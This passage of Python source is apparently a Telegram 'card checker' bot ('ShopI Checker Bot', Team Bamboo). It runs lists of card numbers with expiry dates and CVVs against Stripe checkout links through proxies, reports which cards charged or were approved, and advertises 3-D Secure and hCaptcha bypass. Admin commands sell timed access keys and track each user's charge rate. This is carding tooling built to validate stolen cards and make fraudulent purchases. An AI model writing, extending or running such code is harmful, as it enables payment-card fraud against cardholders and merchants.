            f"{E_CASH} {fb('Bank')}    : {fbe(bin_info.get('bank','Unknown'))}\n"
            f"{E_SPRK} {fb('Brand')}   : {fbe(bin_info.get('brand','?'))} "
            f"{fbe(bin_info.get('type','?'))} {fbe(bin_info.get('level','?'))}\n"
            f"{E_GLOB} {fb('Country')} : {fbe(bin_info.get('country','Unknown'))}\n\n"
            f"{E_NOTE} {fb('Message')} : {fbe(result.get('result_msg','')[:120])}\n"
            f"{E_SREN} {fb('hCaptcha')}: {hcap}\n\n"
            f"━ {E_CRWN} {fb('Bypassed By Sir Kamal')}\n"
            f"━ {E_PRAY} {fb('Special Thanks Ghost')}\n"
            f"━ {ZANGI} {fb('Developer Zangi')}\n"
            f"━ {E_STAR} {fb('By')} @{esc(update.effective_user.username or str(uid))}"
        )
    await wait_msg.edit_text(reply, parse_mode=ParseMode.HTML)

    # ── Follow-up success message on charge ───────────────────────────────────
    if status == "charged":
        merchant = esc(result.get("merchant") or "Unknown")
        amount   = esc(result.get("price_display") or "—")
        await update.message.reply_html(
            f"{E_PRTY} {fb('PAYMENT SUCCESSFUL')} {E_FIRE}\n\n"
            f"{E_CASH} {fb('Amount')}   : {amount}\n"
            f"{E_CART} {fb('Merchant')} : {merchant}\n"
            f"{E_CARD} {fb('Card')}     : <code>{'*' * 12}{esc(card_str[-4:])}</code>\n\n"
            f"{E_CRWN} {fb('Congrats! Payment went through.')}\n"
            f"{E_STAR} {fb('By')} @{esc(update.effective_user.username or str(uid))}"
        )


async def cmd_mhit(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return

    # Parse full message text to support newline-separated cards
    raw_text = update.message.text or ""
    parts = raw_text.split(None, 2)          # [cmd, url, rest]

    if len(parts) < 3:
        await update.message.reply_html(
            f"{BAMBOO} {fb('Team Bamboo')}\n\n"
            "<b>Usage:</b>\n"
            "<code>/mhit &lt;checkout_url&gt; &lt;card1&gt; [card2] ...</code>\n\n"
            "<b>Mass (one card per line):</b>\n"
            "<code>/mhit https://checkout.stripe.com/...\n"
            "4111111111111111|12|2026|123\n"
            "5333331111112222|06|2027|456\n"
            "378282246310005|09|2025|789</code>\n\n"
            "<b>Card format:</b> <code>number|mm|yyyy|cvv</code>\n"
            "<i>Proxy must be set via /setproxy (or pass as last arg if no | in it)</i>"
        )
        return

    checkout_url = parts[1].strip()
    card_block   = parts[2]
    uid          = update.effective_user.id

    # Split card block by any whitespace (spaces, newlines)
    raw_tokens = card_block.split()

    # Separate cards (contain |) from optional trailing proxy (no |)
    cards: list[str] = []
    proxy_arg: str | None = None
    for tok in raw_tokens:
        if "|" in tok:
            cards.append(tok.strip())
        else:
            proxy_arg = tok.strip()   # last non-card token → proxy

    if not cards:
        await update.message.reply_html(
            f"{E_X} <b>No valid cards found.</b>\n"
            "Card format: <code>number|mm|yyyy|cvv</code>"
        )
        return

    # Validate all cards up front
    parsed_cards = []
    bad = []
    for c in cards:
        p = parse_co_card(c)
        if p:
            parsed_cards.append((c, p))
        else:
            bad.append(c)

    if bad:
        await update.message.reply_html(
            f"{E_X} <b>{len(bad)} invalid card(s) — skipped.</b>\n"
            + "\n".join(f"• <code>{esc(b[:30])}</code>" for b in bad[:5])
        )
        if not parsed_cards:
            return

    if proxy_arg:
        proxy_list_db = [proxy_arg]
    else:
        proxy_list_db = db.get_proxy_list(uid)
    proxy_str = proxy_list_db[0] if proxy_list_db else ""
    if not proxy_str:
        await update.message.reply_html(
            f"{E_X} <b>No proxy configured.</b>\n\n"
            "Set one first: <code>/setproxy host:port:user:pass</code>\n"
            "Or append inline: <code>/mhit &lt;url&gt; &lt;cards...&gt; host:port:u:p</code>"
        )
        return

    total = len(parsed_cards)
    limit = 30
    if total > limit:
        parsed_cards = parsed_cards[:limit]
        total = limit
        await update.message.reply_html(
            f"{E_WARN} <b>Limit: {limit} cards per run.</b> First {limit} will be checked."
        )

    # ── Box builder ───────────────────────────────────────────────────────────
    def _s_icon(s: str) -> str:
        return {"charged": "💚", "approved": "🟡"}.get(s, "🔴")

    def _s_label(s: str) -> str:
        return {
            "charged":  f"CHARGED {E_OK}",
            "approved": f"APPROVED {E_FIRE}",
            "error":    f"ERROR {E_X}",
        }.get(s, f"DECLINED {E_X}")

    def _fmt_result(i: int, card: dict, res: dict, status: str) -> str:
        mf = f"{card['cc']}|{card['mm']}|{card['yy']}|{card['cvv']}"
        icon  = _s_icon(status)
        if res.get("ok"):
            t_str = fb(f"{res['seconds']:.1f}s") if res.get("seconds") is not None else fb("—")
            tds   = f"{E_OK} {fb('3DS Bypassed')}" if res.get("tds_bypassed") else f"{E_X} {fb('3DS Not Bypassed')}"
            if status == "charged":
                status_line = f"{fb('CHARGED')} {E_OK} • {fb('Payment Successful')}"
                return (
                    f"{icon} <code>{mf}</code>\n"
                    f"       {status_line}\n"
                    f"       {E_ALRM} {t_str} ↳ {tds}"
                )
            elif status == "approved":
                status_line = f"{fb('APPROVED')} 🟡 • {fb('Card Approved')}"
                return (
                    f"{icon} <code>{mf}</code>\n"
                    f"       {status_line}\n"
                    f"       {E_ALRM} {t_str} ↳ {tds}"
                )
            else:
                reason = fbe((res.get("result_msg") or "Declined")[:60])
                return (
                    f"{E_X} <code>{mf}</code>\n"
                    f"       {fb('DECLINED')} {E_X} • {fb('Payment Failed')}\n"
                    f"       {E_ALRM} {t_str} ↳ {tds}\n"
                    f"       {E_NOTE} {reason}"
                )
        else:
            err = fbe((res.get("error") or res.get("result_msg") or "Failed")[:60])
            return (
                f"{E_X} <code>{mf}</code>\n"
                f"       {fb('DECLINED')} {E_X} • {fb('Payment Failed')}\n"
                f"       {E_NOTE} {err}"
            )

    from urllib.parse import urlparse as _urlparse
    def _short_url(u: str) -> str:
        try:
            p = _urlparse(u)
            return p.netloc or u
        except Exception:
            return u

    def build_box(
        done: list[dict],
        cur_idx: int | None,
        cur_masked: str | None,
        ch: int, ap: int, dc: int,
        finished: bool = False,
        merchant: dict | None = None,
    ) -> str:
        # Header
        lines = [
            f"{BAMBOO} {fb('Team Bamboo')}",
            "",
        ]
        # Merchant block — shown as soon as data is available
        if merchant:
            lines += [
                f"{fb('━━━')} {E_CART} {fb('Merchant')} {fb('━━━')}",
                f"{E_GOLD} {fb('Store')}   : {fbe(merchant.get('store','Unknown'))}",
                f"{E_PACK} {fb('Product')} : {fbe(merchant.get('product','Unknown'))}",
                f"{E_DOLR} {fb('Amount')}  : {fbe(merchant.get('amount','-'))}",
                f"{E_PIN} {fb('Url')}: <code>{esc(merchant.get('url') or checkout_url)}</code>",
                "",
            ]
        # Status line
        if finished:
            lines.append(f"{E_OK} {fb('Done')} — {fb(str(total))}/{fb(str(total))} {fb('checked')}")
        else:
            lines.append(f"{E_WAIT} {fb('Checking')} {fb(str(cur_idx))}/{fb(str(total))}")
        # Tally
        lines.append(
            f"{E_OK} {fb('Charged')}: {fb(str(ch))}  "
            f"{E_FIRE} {fb('Approved')}: {fb(str(ap))}  "
            f"{E_X} {fb('Declined')}: {fb(str(dc))}"
        )
        lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
        # Completed results
        for r in done:
            lines.append(_fmt_result(r["idx"], r["card"], r["result"], r["status"]))
        # Current card placeholder
        if not finished and cur_masked:
            lines.append(
                f"{E_WAIT} <code>{cur_masked}</code>\n"
                f"       ↳ {fb('Checking now...')}"
            )
        # Footer
        lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
        if finished:
            lines.append(
                f"━ {E_CRWN} {fb('Bypassed By Sir Kamal')}\n"
                f"━ {E_PRAY} {fb('Special Thanks Ghost')}\n"
                f"━ {ZANGI} {fb('Developer Zangi')}\n"
                f"━ {E_STAR} {fb('By')} @{esc(update.effective_user.username or str(uid))}"
            )
        # Telegram 4096-char safety: trim oldest results if too long
        text = "\n".join(lines)
        if len(text) > 4000:
            text = text[:3950] + "\n<i>…(truncated)</i>"
        return text

    # ── Initial message ───────────────────────────────────────────────────────
    wait_msg = await update.message.reply_html(
        build_box([], 1, None, 0, 0, 0, merchant=None)
    )

    done_results: list[dict] = []
    ch = ap = dc = 0
    merchant_info: dict | None = None

    for idx, (card_str, card) in enumerate(parsed_cards, 1):
        masked = f"{card['cc'][:6]}••••••{card['cc'][-4:]}"

        # Show card as "Checking now…" before we hit the API
        try:
            await wait_msg.edit_text(
                build_box(done_results, idx, masked, ch, ap, dc, merchant=merchant_info),
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass

        # Run the check (blocking → thread)
        try:
            result = await asyncio.to_thread(
                run_hit_check,
                checkout_url,
                card_str,
                proxy_data=proxy_str,
                proxy_list=proxy_list_db,
                max_proxy_retries=max(1, len(proxy_list_db)),
            )
        except Exception as exc:
            result = {"ok": False, "error": str(exc)[:120]}

        status = result.get("result_status", "declined") if result.get("ok") else "error"

        # ── Detect dead checkout — stop immediately ────────────────────────────
        _dead_phrases = (
            "no longer active", "expired", "checkout session",
            "session has expired", "already been", "payment link",
            "link is no longer", "link has expired", "order already",
        )
        _err_text = (
            (result.get("result_msg") or "") + " " + (result.get("error") or "")
        ).lower()
        if any(p in _err_text for p in _dead_phrases):
            done_results.append({
                "idx": idx, "card": card,
                "result": result, "status": status,
            })
            dc += 1
            try:
                await wait_msg.edit_text(
                    build_box(done_results, None, None, ch, ap, dc,
                              finished=True, merchant=merchant_info),
                    parse_mode=ParseMode.HTML,
                )
            except Exception:
                pass
            await update.message.reply_html(
                "⛔ <b>Checkout expired / no longer active — stopped early.</b>"
            )
            return
        # ──────────────────────────────────────────────────────────────────────

        if status == "charged":   ch += 1
        elif status == "approved": ap += 1
        else:                      dc += 1

        if result.get("ok"):
            db.update_stats(uid, status)
            # Capture merchant info from first successful response
            if merchant_info is None:
                site_url = (
                    result.get("success_url")
                    or result.get("return_url")
                    or result.get("redirect_url")
                    or checkout_url
                )
                merchant_info = {
                    "store":   result.get("merchant", "Unknown"),
                    "product": result.get("product", "Unknown"),
                    "amount":  result.get("price_display", "-"),
                    "url":     site_url,
                }
            if status == "charged":
                asyncio.create_task(send_charge_notify(
                    card_str,
                    update.effective_user.username or "",
                    uid,
                    result,
                ))

        done_results.append({
            "idx": idx, "card": card,
            "result": result, "status": status,
        })

    # Final update — all results, no "Checking…" placeholder
    try:
        await wait_msg.edit_text(
            build_box(done_results, None, None, ch, ap, dc, finished=True, merchant=merchant_info),
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        pass


async def cmd_check(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return

    if not ctx.args:
        await update.message.reply_html(
            f"{E_X} <b>Usage:</b> <code>/check &lt;card&gt;</code>\n"
            "Format: <code>number|mm|yyyy|cvv</code>"
        )
        return

    card_str = ctx.args[0]
    card = parse_co_card(card_str)
    if not card:
        await update.message.reply_html(
            f"{E_X} <b>Invalid card format.</b>\n"
            "Use: <code>number|mm|yyyy|cvv</code>"
        )
        return

    bin6 = card["cc"][:6]
    wait = await update.message.reply_html(
        f"{E_SRCH} Looking up BIN <code>{bin6}</code>..."
    )

    try:
        info = await asyncio.to_thread(bin_lookup, bin6)
    except Exception as exc:
        await wait.edit_text(
            f"{E_X} BIN lookup error: <code>{esc(str(exc)[:200])}</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    masked = f"{card['cc'][:6]}••••••{card['cc'][-4:]}"
    await wait.edit_text(
        f"{ZANGI} {fb('BIN LOOKUP')} {E_SRCH}\n\n"
        f"<b>{E_CARD} Card    :</b> <code>{masked}</code>\n"
        f"<b>{E_ALRM} Expiry  :</b> {card['mm']}/{card['yy']}\n\n"
        f"<b>━━━ BIN Details ━━━</b>\n"
        f"<b>{E_CASH} Bank    :</b> {esc(info.get('bank','Unknown'))}\n"
        f"<b>{E_SPRK} Brand   :</b> {esc(info.get('brand','Unknown'))}\n"
        f"<b>📋 Type    :</b> {esc(info.get('type','Unknown'))}\n"
        f"<b>{E_STAR} Level   :</b> {esc(info.get('level','Unknown'))}\n"
        f"<b>{E_GLOB} Country :</b> {esc(info.get('country','Unknown'))}",
        parse_mode=ParseMode.HTML,
    )


# ═══════════════════════════════════════════════════════════════════════════════
#  ADMIN COMMANDS
# ═══════════════════════════════════════════════════════════════════════════════

async def cmd_auth(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    if len(ctx.args) < 2:
        await update.message.reply_html(
            f"{E_X} <b>Usage:</b> <code>/auth &lt;user_id&gt; &lt;days&gt;</code>"
        )
        return

    try:
        target_id = int(ctx.args[0])
        days      = int(ctx.args[1])
    except ValueError:
        await update.message.reply_html(f"{E_X} <b>Invalid args.</b> Provide numeric user_id and days.")
        return

    try:
        chat      = await ctx.bot.get_chat(target_id)
        fname     = chat.first_name or str(target_id)
        uname     = chat.username or ""
    except Exception:
        fname, uname = str(target_id), ""

    expires_at = db.upsert_user(target_id, uname, fname, days, update.effective_user.id)
    exp_str    = datetime.fromisoformat(expires_at).strftime("%Y-%m-%d %H:%M UTC")

    await update.message.reply_html(
        f"{E_OK} <b>User Authorized</b>\n\n"
        f"<b>{E_PIN} ID      :</b> <code>{target_id}</code>\n"
        f"<b>{E_LIKE} Name    :</b> {esc(fname)}\n"
        f"<b>{E_WAIT} Days    :</b> {days}\n"
        f"<b>{E_ALRM} Expires :</b> {exp_str}"
    )

    try:
        await ctx.bot.send_message(
            target_id,
            f"{ZANGI} {fb('AUTHORIZED')} {E_OK}\n\n"
            f"<b>{E_WAIT} Duration :</b> {days} days\n"
            f"<b>{E_ALRM} Expires  :</b> {exp_str}\n\n"
            f"Use /cmds to see available commands.",
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        pass


async def cmd_deauth(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    if not ctx.args:
        await update.message.reply_html(f"{E_X} <b>Usage:</b> <code>/deauth &lt;user_id&gt;</code>")
        return

    try:
        target_id = int(ctx.args[0])
    except ValueError:
        await update.message.reply_html(f"{E_X} Invalid user_id.")
        return

    db.deauth_user(target_id)
    await update.message.reply_html(
        f"🔴 <b>User Deauthorized</b>\n"
        f"<b>{E_PIN} ID :</b> <code>{target_id}</code>"
    )
    try:
        await ctx.bot.send_message(
            target_id,
            "🔴 <b>Your access has been revoked.</b>\n"
            "Contact the administrator for reauthorization.",
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        pass


async def cmd_adddays(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    if len(ctx.args) < 2:
        await update.message.reply_html(
            f"{E_X} <b>Usage:</b> <code>/adddays &lt;user_id&gt; &lt;days&gt;</code>"
        )
        return

    try:
        target_id = int(ctx.args[0])
        days      = int(ctx.args[1])
    except ValueError:
        await update.message.reply_html(f"{E_X} Invalid args.")
        return

    if db.add_days(target_id, days):
        await update.message.reply_html(
            f"{E_OK} Added <b>{days} days</b> to <code>{target_id}</code>"
        )
        try:
            await ctx.bot.send_message(
                target_id,
                f"{E_FIRE} <b>{days} days</b> have been added to your account!",
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass
    else:
        await update.message.reply_html(f"{E_X} User not found in database.")


async def cmd_genkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    days = 30
    if ctx.args:
        try:
            days = int(ctx.args[0])
        except ValueError:
            await update.message.reply_html(f"{E_X} Invalid days value.")
            return

    key = db.create_key(days, update.effective_user.id)
    exp = (datetime.utcnow() + timedelta(days=days)).strftime("%Y-%m-%d")

    await update.message.reply_html(
        f"{ZANGI} {fb('KEY GENERATED')} {E_DIAM}\n\n"
        f"<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>\n"
        f"<code>{key}</code>\n"
        f"<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>\n\n"
        f"<b>{E_WAIT} Valid for :</b> {days} days\n"
        f"<b>{E_ALRM} Expires  :</b> {exp}\n"
        f"<b>{E_LOCK} Status   :</b> Unused\n\n"
        f"<i>Share this key with the user to activate their account.</i>"
    )


async def cmd_genkeys(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    """Mass key generation: /genkeys <amount> <days>"""
    if not is_admin(update.effective_user.id):
        return

    if len(ctx.args) < 2:
        await update.message.reply_html(
            f"{E_X} <b>Usage:</b> <code>/genkeys &lt;amount&gt; &lt;days&gt;</code>\n\n"
            "<b>Example:</b>\n"
            "<code>/genkeys 10 3</code>  — generate 10 keys valid for 3 days\n"
            "<code>/genkeys 5 30</code>  — generate 5 keys valid for 30 days"
        )
        return

    try:
        amount = int(ctx.args[0])
        days   = int(ctx.args[1])
    except ValueError:
        await update.message.reply_html(f"{E_X} <b>Both amount and days must be numbers.</b>")
        return

    if amount < 1 or amount > 100:
        await update.message.reply_html(f"{E_X} <b>Amount must be between 1 and 100.</b>")
        return
    if days < 1:
        await update.message.reply_html(f"{E_X} <b>Days must be at least 1.</b>")
        return

    uid  = update.effective_user.id
    exp  = (datetime.utcnow() + timedelta(days=days)).strftime("%Y-%m-%d")
    keys = [db.create_key(days, uid) for _ in range(amount)]

    # Build key list — split into multiple messages if too long
    key_lines = "\n".join(keys)
    header = (
        f"{ZANGI} {fb('BATCH KEYS GENERATED')} {E_DIAM}\n\n"
        f"<b>{E_STAT} Count   :</b> {amount} keys\n"
        f"<b>{E_WAIT} Valid   :</b> {days} days each\n"
        f"<b>{E_ALRM} Expires :</b> {exp}\n"
        f"<b>{E_LOCK} Status  :</b> All unused\n\n"
        f"<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>\n"
        f"<code>{key_lines}</code>\n"
        f"<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>\n\n"
        f"<i>Copy and share these keys with users to activate their accounts.</i>"
    )

    # If message too long, send keys as separate chunks
    if len(header) <= 4096:
        await update.message.reply_html(header)
    else:
        # Send header without keys first
        summary = (
            f"{ZANGI} {fb('BATCH KEYS GENERATED')} {E_DIAM}\n\n"
            f"<b>{E_STAT} Count   :</b> {amount} keys\n"
            f"<b>{E_WAIT} Valid   :</b> {days} days each\n"
            f"<b>{E_ALRM} Expires :</b> {exp}\n"
            f"<b>{E_LOCK} Status  :</b> All unused\n\n"
            f"<i>Keys sent below in chunks.</i>"
        )
        await update.message.reply_html(summary)
        # Send keys in batches of 20
        chunk_size = 20
        for i in range(0, len(keys), chunk_size):
            chunk = keys[i:i + chunk_size]
            chunk_text = (
                f"<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>\n"
                f"<code>" + "\n".join(chunk) + "</code>\n"
                f"<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>"
            )
            await update.message.reply_html(chunk_text)


async def cmd_delkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return
    if not ctx.args:
        await update.message.reply_html(f"{E_X} <b>Usage:</b> <code>/delkey &lt;KEY&gt;</code>")
        return
    key_val = ctx.args[0].upper()
    if db.delete_key(key_val):
        await update.message.reply_html(f"{E_OK} Key <code>{esc(key_val)}</code> deleted.")
    else:
        await update.message.reply_html(f"{E_X} Key not found or already used (cannot delete).")


async def cmd_keys(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    keys = db.get_all_keys()
    if not keys:
        await update.message.reply_html("📭 No keys have been generated yet.")
        return

    lines = [
        f"{ZANGI} {fb('ALL KEYS')} ({len(keys)}) {E_DIAM}\n"
    ]
    for k in keys[:20]:
        if k["used_by"]:
            badge = f"{E_OK} Used by <code>{k['used_by']}</code>"
        else:
            badge = f"{E_LOCK} Unused"
        lines.append(
            f"<code>{esc(k['key_value'])}</code>\n"
            f"  {E_WAIT} {k['days']}d | {badge} | {(k['created_at'] or '')[:10]}\n"
        )
    if len(keys) > 20:
        lines.append(f"\n<i>Showing 20 of {len(keys)} keys.</i>")

    await update.message.reply_html("\n".join(lines))


async def cmd_users(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    users = db.get_all_users()
    if not users:
        await update.message.reply_html("📭 No users in the database yet.")
        return

    lines = [
        f"{ZANGI} {fb('ALL USERS')} ({len(users)}) {E_ANON}\n"
    ]
    for u in users[:15]:
        badge = status_badge(u)
        total = u["checks_done"] or 0
        lines.append(
            f"<b>{E_PIN} {u['user_id']}</b> — {esc(u['first_name'] or 'Unknown')}\n"
            f"  {badge} | {days_left(u['expires_at'])} | {E_STAT} {total} checks\n"
        )
    if len(users) > 15:
        lines.append(f"\n<i>...and {len(users)-15} more. Use /status &lt;uid&gt;.</i>")

    await update.message.reply_html("\n".join(lines))


async def cmd_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    if not ctx.args:
        await update.message.reply_html(f"{E_X} <b>Usage:</b> <code>/status &lt;user_id&gt;</code>")
        return

    try:
        target_id = int(ctx.args[0])
    except ValueError:
        await update.message.reply_html(f"{E_X} Invalid user_id.")
        return

    row = db.get_user(target_id)
    if not row:
        await update.message.reply_html(f"{E_X} User not found in database.")
        return

    total    = row["checks_done"] or 0
    charged  = row["charged"]     or 0
    approved = row["approved"]    or 0
    declined = row["declined"]    or 0
    rate     = f"{charged/total*100:.1f}%" if total else "—"

    await update.message.reply_html(
        f"{ZANGI} {fb('USER STATUS REPORT')} {E_STAT}\n\n"
        f"<b>{E_PIN} User ID    :</b> <code>{row['user_id']}</code>\n"
        f"<b>{E_LIKE} Name       :</b> {esc(row['first_name'] or 'Unknown')}\n"
        f"<b>{E_STAR} Username   :</b> @{esc(row['username'] or 'N/A')}\n\n"
        f"<b>━━━ {E_LOCK} Access ━━━</b>\n"
        f"<b>{E_STAT} Status     :</b> {status_badge(row)}\n"
        f"<b>{E_WAIT} Expires    :</b> {days_left(row['expires_at'])}\n"
        f"<b>📅 Joined     :</b> {(row['created_at'] or '')[:10]}\n"
        f"<b>{E_DIAM} Key Used   :</b> <code>{esc(row['key_used'] or 'Direct')}</code>\n"
        f"<b>👮 Authed By  :</b> <code>{row['authorized_by'] or '—'}</code>\n\n"
        f"<b>━━━ {E_STAT} Statistics ━━━</b>\n"
        f"<b>{E_STAT} Total      :</b> {total}\n"
        f"<b>{E_CASH} Charged    :</b> {charged}\n"
        f"<b>{E_OK} Approved   :</b> {approved}\n"
        f"<b>{E_X} Declined   :</b> {declined}\n"
        f"<b>{E_STAT} Charge Rate:</b> {rate}\n\n"
        f"<b>{E_GLOB} Proxy      :</b> <code>{esc(row['proxy'] or 'Not set')}</code>"
    )


async def cmd_broadcast(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    if not ctx.args:
        await update.message.reply_html(
            f"{E_X} <b>Usage:</b> <code>/broadcast &lt;message&gt;</code>"
        )
        return

    text  = " ".join(ctx.args)
    users = db.get_all_users()
    status_msg = await update.message.reply_html(
        f"📡 <b>Broadcasting to {len(users)} users...</b>"
    )

    sent = failed = 0
    for u in users:
        try:
            await ctx.bot.send_message(
                u["user_id"],
                f"{E_ANON} <b>Announcement</b>\n\n{esc(text)}",
                parse_mode=ParseMode.HTML,
            )
            sent += 1
        except Exception:
            failed += 1
        await asyncio.sleep(0.05)

    await status_msg.edit_text(
        f"📡 <b>Broadcast Complete</b>\n\n"
        f"{E_OK} Delivered : {sent}\n"
        f"{E_X} Failed    : {failed}",
        parse_mode=ParseMode.HTML,
    )


# ═══════════════════════════════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════════════════════════════

async def cmd_chatid(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat = update.effective_chat
    await update.message.reply_html(
        f"<b>Chat ID:</b> <code>{chat.id}</code>\n"
        f"<b>Title  :</b> {html.escape(chat.title or 'N/A')}\n"
        f"<b>Type   :</b> {chat.type}"
    )


def main() -> None:
    app = Application.builder().token(BOT_TOKEN).build()

    # User commands
    app.add_handler(CommandHandler("chatid",   cmd_chatid))
    app.add_handler(CommandHandler("start",    cmd_start))
    app.add_handler(CommandHandler(["cmds", "help", "commands"], cmd_cmds))
    app.add_handler(CommandHandler("me",       cmd_me))
    app.add_handler(CommandHandler("setproxy",   cmd_setproxy))
    app.add_handler(CommandHandler("checkproxy", cmd_checkproxy))
    app.add_handler(CommandHandler("delproxy",   cmd_delproxy))
    app.add_handler(CommandHandler("hit",        cmd_hit))
    app.add_handler(CommandHandler("mhit",       cmd_mhit))
    app.add_handler(CommandHandler("check",      cmd_check))

    # Admin commands
    app.add_handler(CommandHandler("auth",      cmd_auth))
    app.add_handler(CommandHandler("deauth",    cmd_deauth))
    app.add_handler(CommandHandler("adddays",   cmd_adddays))
    app.add_handler(CommandHandler("genkey",    cmd_genkey))
    app.add_handler(CommandHandler("genkeys",   cmd_genkeys))
    app.add_handler(CommandHandler("delkey",    cmd_delkey))
    app.add_handler(CommandHandler("keys",      cmd_keys))
    app.add_handler(CommandHandler("users",     cmd_users))
    app.add_handler(CommandHandler("status",    cmd_status))
    app.add_handler(CommandHandler("broadcast", cmd_broadcast))

    print(f"{E_OK} ShopI Checker Bot is online.")
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
